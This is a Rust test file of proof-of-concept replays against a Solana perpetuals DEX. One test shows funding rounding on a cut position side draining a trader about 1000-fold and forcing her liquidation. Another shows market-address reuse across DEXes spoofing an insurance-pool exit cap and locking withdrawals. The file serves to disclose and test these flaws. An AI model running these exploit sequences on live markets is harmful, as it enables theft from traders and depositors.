//! Replays: rounding on a side that was cut, and an insurance pool against a market of another DEX.
use super::*;
use crate::new_market::{ix_new_market, market_without_price, Terms};
use crate::world::*;

const ADAPTER_SIZE: usize = 472;
const FEED_ID: [u8; 32] = [0x42; 32];
const POOL_SHARES_OFF: usize = 16;
const RECEIPT_SIZE: usize = 128;
const REC_SHARES_OFF: usize = 8;
const REC_EXIT_CAP_OFF: usize = 112;

fn ro(k: Address) -> AccountMeta {
    AccountMeta::new_readonly(k, false)
}
fn rw(k: Address) -> AccountMeta {
    AccountMeta::new(k, false)
}

fn set_pyth_price(w: &mut World, feed: Address, feed_owner: Address, price_e6: u64, conf_e6: u64) {
    let mut clock: Clock = w.svm.get_sysvar();
    if clock.unix_timestamp < 1_760_000_000 {
        clock.unix_timestamp = 1_760_000_000;
    } else {
        clock.unix_timestamp += 1;
    }
    w.svm.set_sysvar(&clock);
    let mut data = vec![0u8; 133];
    data[0..8].copy_from_slice(&[34, 241, 35, 99, 157, 126, 244, 205]); // DISC_PYTH_V2
    data[40] = 1; // Full verification
    data[41..73].copy_from_slice(&FEED_ID);
    data[73..81].copy_from_slice(&price_e6.to_le_bytes());
    data[81..89].copy_from_slice(&conf_e6.to_le_bytes());
    data[89..93].copy_from_slice(&(-6i32).to_le_bytes());
    data[93..101].copy_from_slice(&clock.unix_timestamp.to_le_bytes());
    data[125..133].copy_from_slice(&clock.slot.to_le_bytes());
    w.svm
        .set_account(
            feed,
            Account { lamports: 10_000_000, data, owner: feed_owner, executable: false, rent_epoch: 0 },
        )
        .unwrap();
}

fn setup_pyth_adapter(
    w: &mut World,
    adp_prog: Address,
    terms: Terms,
    init_price_e6: u64,
    funding_bps: u64,
) -> (Address, Address, Address, Address, Address) {
    let adapter = create_prog_acc_kp(&mut w.svm, &adp_prog, ADAPTER_SIZE);
    let orac_auth = Address::find_program_address(&[b"orac", adapter.pubkey().as_ref()], &adp_prog).0;
    let mkt = market_without_price(&mut w.svm, &w.payer, w.core, w.dex, w.mint, orac_auth, &terms);
    w.markets.push(mkt);
    let (feed, feed_owner) = (Address::new_unique(), Address::new_unique());
    set_pyth_price(w, feed, feed_owner, init_price_e6, 0);

    // InitAdapter (plain Pyth)
    let mut data = vec![0u8; 109];
    data[0] = 0; // Init
    data[1] = 0; // hasQuote = 0
    data[2] = 1; // FEED_PYTH_V2
    data[4..12].copy_from_slice(&60u64.to_le_bytes()); // maxFeedAge
    data[12..20].copy_from_slice(&100u64.to_le_bytes()); // maxConfBps
    data[20..28].copy_from_slice(&funding_bps.to_le_bytes()); // fundingBps
    data[28..60].copy_from_slice(&FEED_ID);
    let ix_init = Instruction {
        program_id: adp_prog,
        accounts: vec![
            AccountMeta::new(adapter.pubkey(), true),
            ro(orac_auth),
            ro(w.core),
            ro(mkt),
            ro(feed),
        ],
        data,
    };
    w.send(ix_init, &[&adapter]).unwrap();

    // First record + crank sets initial mark price
    w.wait(1);
    set_pyth_price(w, feed, feed_owner, init_price_e6, 0);
    record_and_crank(w, adp_prog, adapter.pubkey(), feed, mkt, orac_auth);
    (mkt, adapter.pubkey(), orac_auth, feed, feed_owner)
}

fn record_and_crank(
    w: &mut World,
    adp_prog: Address,
    adapter: Address,
    feed: Address,
    mkt: Address,
    orac_auth: Address,
) {
    let ix_rec = Instruction {
        program_id: adp_prog,
        accounts: vec![rw(adapter), ro(feed)],
        data: vec![2, 1], // Op 2 Record, format 1 (Pyth base)
    };
    let ix_crank = Instruction {
        program_id: adp_prog,
        accounts: vec![ro(adapter), rw(mkt), ro(orac_auth), ro(w.core)],
        data: vec![1], // Op 1 Crank
    };
    w.send_all(&[ix_rec, ix_crank], &[]).unwrap();
}

#[test]
fn cut_side_price_moves_do_not_cancel() {
    fn run_case(funding_cfg: u64, direct_funding_only: bool) -> (u64, u64, u64, u64, bool, u64, u64) {
        let mut w = World::new();
        let adp_prog = Address::new_unique();
        w.svm.add_program(adp_prog, &elf("oracle_adapter.so")).unwrap();

        let init_price = 20_000u64; // $0.02 (>= BPS_DEN = 10_000)
        // Live round-16-style risk params: im=500bps, mm=250bps, liqFee=50bps, maxMove=5bps (or 50bps for faster ADL setup)
        // Use maxMoveBps = 50 (still allowed: 5*50 + 50 + 3 = 303 <= mm=500, im=1000) or live maxMove=5, mm=250, im=500!
        // Let's use LIVE round-16 parameters: im=500, mm=250, liqFee=50, maxMove=5, maxFront=5000!
        let terms = Terms {
            im_bps: 500,
            mm_bps: 250,
            liq_fee_bps: 50,
            trade_fee_bps: 0,
            max_move_bps: 5,
            max_oi: 10_000_000 * U,
            min_mm: U, // $1.00
            max_staleness: 500,
            funding_cfg,
            max_front_bps: 5000,
            ..Terms::of(w.admin.pubkey())
        };
        let (mkt, adapter, orac_auth, feed, feed_owner) = if direct_funding_only {
            let mkt = market_without_price(&mut w.svm, &w.payer, w.core, w.dex, w.mint, w.admin.pubkey(), &terms);
            w.markets.push(mkt);
            w.wait(1);
            w.price(mkt, init_price);
            (mkt, Address::default(), Address::default(), Address::default(), Address::default())
        } else {
            setup_pyth_adapter(&mut w, adp_prog, terms, init_price, 1) // fundBps = 1 (live!)
        };

        // Buffer large enough so Bob's bad-debt close keeps market ACTIVE.
        w.donate(DEPOSIT_BUFFER, mkt, 100_000 * U);

        // Alice goes LONG 10,000,000 coins ($200,000 notional at $0.02; im=$10,000, mm=$5,000).
        // Bob goes SHORT 9,990,000 coins ($199,800 notional; im=$9,990, mm=$4,995) with $10,000 collateral.
        // Charlie goes SHORT 10,000 coins ($200 notional; im=$10, mm=$5).
        let alice = w.owner(50_000 * U);
        let bob = w.owner(10_000 * U);
        let charlie = w.owner(10_000 * U);
        w.trade(mkt, &alice, &bob, 9_990_000 * U).unwrap();
        w.trade(mkt, &alice, &charlie, 10_000 * U).unwrap();

        // Push price up until Bob is broke ($0.020000 -> $0.021200 => Bob loses ~$11,988 > $10,000).
        let mut p = init_price;
        while p < 21_200 {
            w.wait(2);
            let step = (p * 5 / 10_000).max(1);
            p = (p + step).min(21_200);
            if direct_funding_only {
                w.price(mkt, p);
            } else {
                set_pyth_price(&mut w, feed, feed_owner, p, 0);
                record_and_crank(&mut w, adp_prog, adapter, feed, mkt, orac_auth);
            }
        }
        // Close Bob via Op 12 -> cuts LONG side to exact 1,000:1 (`oiLong = 10,000 * U`, `rawBasisLong = 10,000,000 * U`)!
        w.send(w.whole_portfolio_ix(vec![12], bob.pfl), &[]).unwrap();
        assert_eq!(w.of_market(mkt, "status"), ACTIVE, "market must stay ACTIVE at 1000:1 cut");
        assert_eq!(w.of_market(mkt, "oiLong"), 10_000 * U);
        assert_eq!(w.of_market(mkt, "rawBasisLong"), 10_000_000 * U);
        // Settle Alice & Charlie cleanly, then have Alice withdraw excess collateral down to $10.65 (just above IM)
        // and move price down slightly to $0.020670 so Alice sits healthy (+$0.18 above MM) before flat oscillation.
        w.refresh(alice.pfl);
        w.refresh(charlie.pfl);
        w.refresh(alice.pfl);

        let liq = w.owner(50_000 * U);
        let excess = w.money(&alice).saturating_sub(10_650_000);
        if excess > 0 {
            w.withdraw(&alice, excess).unwrap();
        }
        // Move $0.021200 -> $0.020670 (pure price move) so Alice holds ~$5.35 equity vs $5.1675 MM (+$0.18 healthy buffer)
        let mut p2 = w.of_market(mkt, "markPrice");
        while p2 > 20_670 {
            w.wait(2);
            let step = (p2 * 5 / 10_000).max(1);
            p2 = p2.saturating_sub(step).max(20_670);
            if direct_funding_only {
                w.price(mkt, p2);
            } else {
                set_pyth_price(&mut w, feed, feed_owner, p2, 0);
                record_and_crank(&mut w, adp_prog, adapter, feed, mkt, orac_auth);
            }
        }
        w.refresh(alice.pfl);
        w.refresh(charlie.pfl);
        w.refresh(alice.pfl);

        // Confirm Alice is strictly healthy before flat-market oscillation (Takeover MUST fail with Custom(116))
        let pre_takeover = w.takeover(mkt, &alice, &liq);
        assert!(pre_takeover.is_err(), "Alice must start healthy before flat oscillation");

        let base_price = w.of_market(mkt, "markPrice"); // 20,670 ($0.02067)
        let alice_start = w.money(&alice);
        let charlie_start = w.money(&charlie);
        let pool_start = w.of_market(mkt, "realizedPool");

        if direct_funding_only {
            // Direct Op 4: 200 slots of unchanged price with funding = 1 index unit/slot (longs pay shorts).
            // True funding on 10,000 coins = 10,000 * 1 / 10,000 = 1 atom/slot -> 200 atoms total.
            let admin = w.admin.insecure_clone();
            for _ in 0..200 {
                w.wait(1);
                let ix = ix_update_oracle(w.core, mkt, admin.pubkey(), base_price, 0, 1);
                w.send(ix, &[&admin]).unwrap();
            }
        } else {
            // Real OracleAdapter: 200 flat round-trips (base_price -> base_price - 1 -> base_price), 2 slots per crank.
            // Net price change = $0.00, net funding = $0.00!
            for _ in 0..200 {
                w.wait(2);
                set_pyth_price(&mut w, feed, feed_owner, base_price - 1, 0);
                record_and_crank(&mut w, adp_prog, adapter, feed, mkt, orac_auth);
                w.wait(2);
                set_pyth_price(&mut w, feed, feed_owner, base_price, 0);
                record_and_crank(&mut w, adp_prog, adapter, feed, mkt, orac_auth);
            }
        }
        w.refresh(alice.pfl);
        w.refresh(charlie.pfl);
        w.refresh(alice.pfl);
        w.check();

        let alice_loss = alice_start.saturating_sub(w.money(&alice));
        let charlie_gain = w.money(&charlie).saturating_sub(charlie_start);
        let charlie_loss = charlie_start.saturating_sub(w.money(&charlie));
        let pool_gain = w.of_market(mkt, "realizedPool").saturating_sub(pool_start);
        let liquidated = w.takeover(mkt, &alice, &liq).is_ok();
        (
            alice_loss,
            charlie_gain,
            charlie_loss,
            pool_gain,
            liquidated,
            w.of_market(mkt, "oiLong"),
            w.of_market(mkt, "rawBasisLong"),
        )
    }

    let (atk_loss, atk_cgain, atk_closs, atk_pool, atk_liq, oi, raw) = run_case(5u64 << 32, false);
    let (ctl_loss, ctl_cgain, ctl_closs, ctl_pool, ctl_liq, _, _) = run_case(0, false);
    let (dir_loss, dir_cgain, dir_closs, dir_pool, dir_liq, _, _) = run_case(5u64 << 32, true);

    println!(
        "1000:1 cut (oi={}, raw={}) over 200 flat +/-1-atom round-trips via OracleAdapter:",
        oi, raw
    );
    println!(
        "  with funding (5 bps per 8 h): alice_loss={} ($ {:.6}), charlie_gain={}, charlie_loss={}, pool_surplus={}, liquidated={}",
        atk_loss, atk_loss as f64 / 1e6, atk_cgain, atk_closs, atk_pool, atk_liq
    );
    println!(
        "  control, no funding:          alice_loss={} ($ {:.6}), charlie_gain={}, charlie_loss={}, pool_surplus={}, liquidated={}",
        ctl_loss, ctl_loss as f64 / 1e6, ctl_cgain, ctl_closs, ctl_pool, ctl_liq
    );
    println!(
        "  DIRECT OP4 (200 slots, f=1 idx): alice_loss={} ($ {:.6}), charlie_gain={}, charlie_loss={}, pool_surplus={}, liquidated={}",
        dir_loss, dir_loss as f64 / 1e6, dir_cgain, dir_closs, dir_pool, dir_liq
    );

    assert_eq!(ctl_loss, 0, "control must have zero bleed");
    assert!(!ctl_liq, "control must stay healthy (Takeover refused)");
    assert_eq!(atk_loss, 200_000, "200 round-trips x 1000 atoms = 200,000 atoms ($0.20) lost");
    assert_eq!(atk_pool, 200_000, "the loss is in realizedPool");
    assert!(atk_liq, "Alice can be taken over at an unchanged price");
    assert_eq!(dir_loss, 200_000, "direct op4: 200 slots x 1000 atoms vs 200 atoms true funding (1000x!)");
    assert_eq!(dir_cgain, 200, "short only receives true 200 atoms");
    assert_eq!(dir_pool, 199_800, "the rest is in realizedPool");
    assert!(dir_liq, "direct op4 1000x overcharge must force Alice into real Takeover liquidation!");
}

#[test]
fn insurance_pool_reads_a_market_of_another_dex() {
    fn run_reuse(same_dex: bool) -> (bool, bool, bool, u64) {
        let mut w = World::new();
        let ins = Address::new_unique();
        w.svm.add_program(ins, &elf("insurance_module.so")).unwrap();

        let wait = 100u64;
        let mkt_kp = create_prog_acc_kp(&mut w.svm, &w.core, size("Market"));
        let mkt = mkt_kp.pubkey();
        let buf_pool = Address::find_program_address(
            &[b"bufp", mkt.as_ref(), &0u64.to_le_bytes(), &wait.to_le_bytes()],
            &ins,
        )
        .0;
        let dex1 = w.dex;
        let vault1 = w.vault;

        // Create Market M1 on DEX 1 (`marketId = 1`) with BufferPool `buf_pool`, no insuranceAuth.
        let terms1 = Terms {
            buffer_auth: buf_pool,
            reward_recipient: w.admin.pubkey(),
            ..w.terms()
        };
        w.send(ix_new_market(w.core, dex1, mkt, w.mint, w.admin.pubkey(), &terms1), &[&mkt_kp]).unwrap();
        w.markets.push(mkt);
        w.wait(1);
        w.price(mkt, PRICE);

        // Init BufferPool (Op 7)
        let ix_init_pool = Instruction {
            program_id: ins,
            accounts: vec![
                rw(buf_pool),
                AccountMeta::new(w.payer.pubkey(), true),
                ro(mkt),
                ro(dex1),
                ro(w.mint),
                ro(w.core),
                ro(SYSTEM_PROGRAM_ID),
            ],
            data: [&[7u8][..], &0u64.to_le_bytes(), &wait.to_le_bytes()].concat(),
        };
        w.send(ix_init_pool, &[]).unwrap();

        // Alice deposits $100 into BufferPool
        let alice = Keypair::new();
        w.svm.airdrop(&alice.pubkey(), 1_000_000_000).unwrap();
        let alice_tok = create_tok_acc(&mut w.svm, &w.mint, &alice.pubkey(), 100 * U);
        let receipt = create_prog_acc_kp(&mut w.svm, &ins, RECEIPT_SIZE);
        let ix_dep = Instruction {
            program_id: ins,
            accounts: vec![
                rw(buf_pool),
                AccountMeta::new(receipt.pubkey(), true),
                AccountMeta::new_readonly(alice.pubkey(), true),
                rw(dex1),
                rw(mkt),
                rw(alice_tok),
                ro(w.mint),
                rw(vault1),
                ro(TOKEN_PROGRAM_ID),
                ro(w.core),
            ],
            data: [&[1u8][..], &(100 * U).to_le_bytes(), &0u64.to_le_bytes()].concat(),
        };
        w.send(ix_dep, &[&receipt, &alice]).unwrap();

        // Real bad debt wipes out M1's $100 buffer -> WINDDOWN -> Clear -> Resolve -> Claim -> CloseMarket!
        let long_t = w.owner(100 * U);
        let short_t = w.owner(50 * U);
        w.trade(mkt, &long_t, &short_t, 5 * U).unwrap(); // $500 notional
        w.prices_without_keeper(&[(mkt, 140 * U)]); // short loses $200 > $50 collateral -> $150 debt > $100 buffer!
        w.send(w.whole_portfolio_ix(vec![12], short_t.pfl), &[]).unwrap();
        assert_eq!(w.of_market(mkt, "buffer"), 0);
        assert_eq!(w.of_market(mkt, "status"), WINDING_DOWN);
        w.refresh(long_t.pfl);
        w.send(w.clear_ix(mkt, long_t.pfl), &[]).unwrap();
        w.send(w.market_ix(RESOLVE, mkt), &[]).unwrap();
        w.send(w.claim_ix(mkt, long_t.pfl), &[]).unwrap();
        // Close M1 via Op 26 -> returns rent and frees address `mkt`!
        let rent_to = w.admin.pubkey();
        w.send(w.close_market_ix(mkt, rent_to), &[]).unwrap();
        assert_eq!(w.svm.get_account(&mkt).map_or(0, |a| a.data.len()), 0);

        // Recreate a new Market M2 at the EXACT SAME address `mkt`:
        // - `same_dex = false`: on a NEW DEX 2 (so `M2.marketId = 1 == Pool1.marketId`!)
        // - Control (`same_dex = true`): on the SAME DEX 1 (so `M2.marketId = 2 != Pool1.marketId`)
        if !same_dex {
            w.new_dex();
        }
        create_prog_acc_at(&mut w.svm, mkt, &w.core, size("Market"));
        let terms2 = Terms { reward_recipient: w.admin.pubkey(), ..w.terms() };
        w.send(ix_new_market(w.core, w.dex, mkt, w.mint, w.admin.pubkey(), &terms2), &[&mkt_kp]).unwrap();
        w.markets.push(mkt);
        w.wait(1);
        w.price(mkt, PRICE);
        // Fund M2's buffer with $100 on DEX 2 (or DEX 1 for control)
        w.donate(DEPOSIT_BUFFER, mkt, 100 * U);

        let shares = read_u64(&w.svm, &receipt.pubkey(), REC_SHARES_OFF);

        // 1. Try RequestWithdraw (Op 4) on Alice's dead DEX-1 Pool 1 passing M2!
        let ix_req = Instruction {
            program_id: ins,
            accounts: vec![ro(buf_pool), rw(receipt.pubkey()), AccountMeta::new_readonly(alice.pubkey(), true), ro(mkt)],
            data: [&[4u8][..], &shares.to_le_bytes()].concat(),
        };
        let req_ok = w.send(ix_req, &[&alice]).is_ok();
        let spoofed_cap = read_u64(&w.svm, &receipt.pubkey(), REC_EXIT_CAP_OFF);

        // 2. If RequestWithdraw succeeded, wait and try WithdrawBuffer (Op 8) — must fail with dexMismatch!
        let mut withdraw_ok = false;
        if req_ok {
            w.wait(wait);
            let ix_wd = Instruction {
                program_id: ins,
                accounts: vec![
                    rw(buf_pool),
                    rw(receipt.pubkey()),
                    AccountMeta::new_readonly(alice.pubkey(), true),
                    ro(dex1),
                    rw(mkt),
                    rw(alice_tok),
                    ro(w.mint),
                    rw(vault1),
                    ro(TOKEN_PROGRAM_ID),
                    ro(w.core),
                ],
                data: [&[8u8][..], &shares.to_le_bytes(), &1u64.to_le_bytes()].concat(),
            };
            let err = w.send(ix_wd, &[&alice]).expect_err("Withdraw against DEX 2 market must fail");
            assert!(err.contains("Custom(127)"), "expected PErr.dexMismatch (127), got {err}");
            withdraw_ok = false;
        }

        // 3. Try Forfeit (Op 6) on Alice's dead Pool 1 passing M2!
        let ix_forfeit = Instruction {
            program_id: ins,
            accounts: vec![
                rw(buf_pool),
                rw(receipt.pubkey()),
                AccountMeta::new_readonly(alice.pubkey(), true),
                ro(mkt),
            ],
            data: vec![6],
        };
        let forfeit_res = w.send(ix_forfeit, &[&alice]);
        let forfeit_ok = forfeit_res.is_ok();
        if !same_dex {
            let err = forfeit_res.unwrap_err();
            assert!(err.contains("Custom(516)"), "expected IErr.sharesWorthSomething (516), got {err}");
        }

        // 4. Try CloseReceipt (Op 3)
        let ix_close = Instruction {
            program_id: ins,
            accounts: vec![rw(receipt.pubkey()), AccountMeta::new(alice.pubkey(), true)],
            data: vec![3],
        };
        let close_ok = w.send(ix_close, &[&alice]).is_ok();

        (req_ok, forfeit_ok, close_ok || withdraw_ok, spoofed_cap)
    }

    let (atk_req, atk_forfeit, atk_close, atk_cap) = run_reuse(false);
    let (ctl_req, ctl_forfeit, ctl_close, ctl_cap) = run_reuse(true);

    println!("InsuranceModule missing Market.dex == Pool.dex check (sibling of e3af06307):");
    println!(
        "  reused on DEX 2, id=1: request_ok={}, spoofed_cap={}, forfeit_ok={}, close_ok={}",
        atk_req, atk_cap, atk_forfeit, atk_close
    );
    println!(
        "  CONTROL (reused on DEX 1, id=2): request_ok={}, spoofed_cap={}, forfeit_ok={}, close_ok={}",
        ctl_req, ctl_cap, ctl_forfeit, ctl_close
    );

    assert!(atk_req && atk_cap > 99 * U, "RequestWithdraw spoofs exitCapPayout from DEX 2 market!");
    assert!(!atk_forfeit && !atk_close, "Forfeit (516) and CloseReceipt (509) permanently blocked!");
    assert!(!ctl_req && ctl_forfeit && ctl_close, "Control cleanly forfeits and closes receipt!");
}
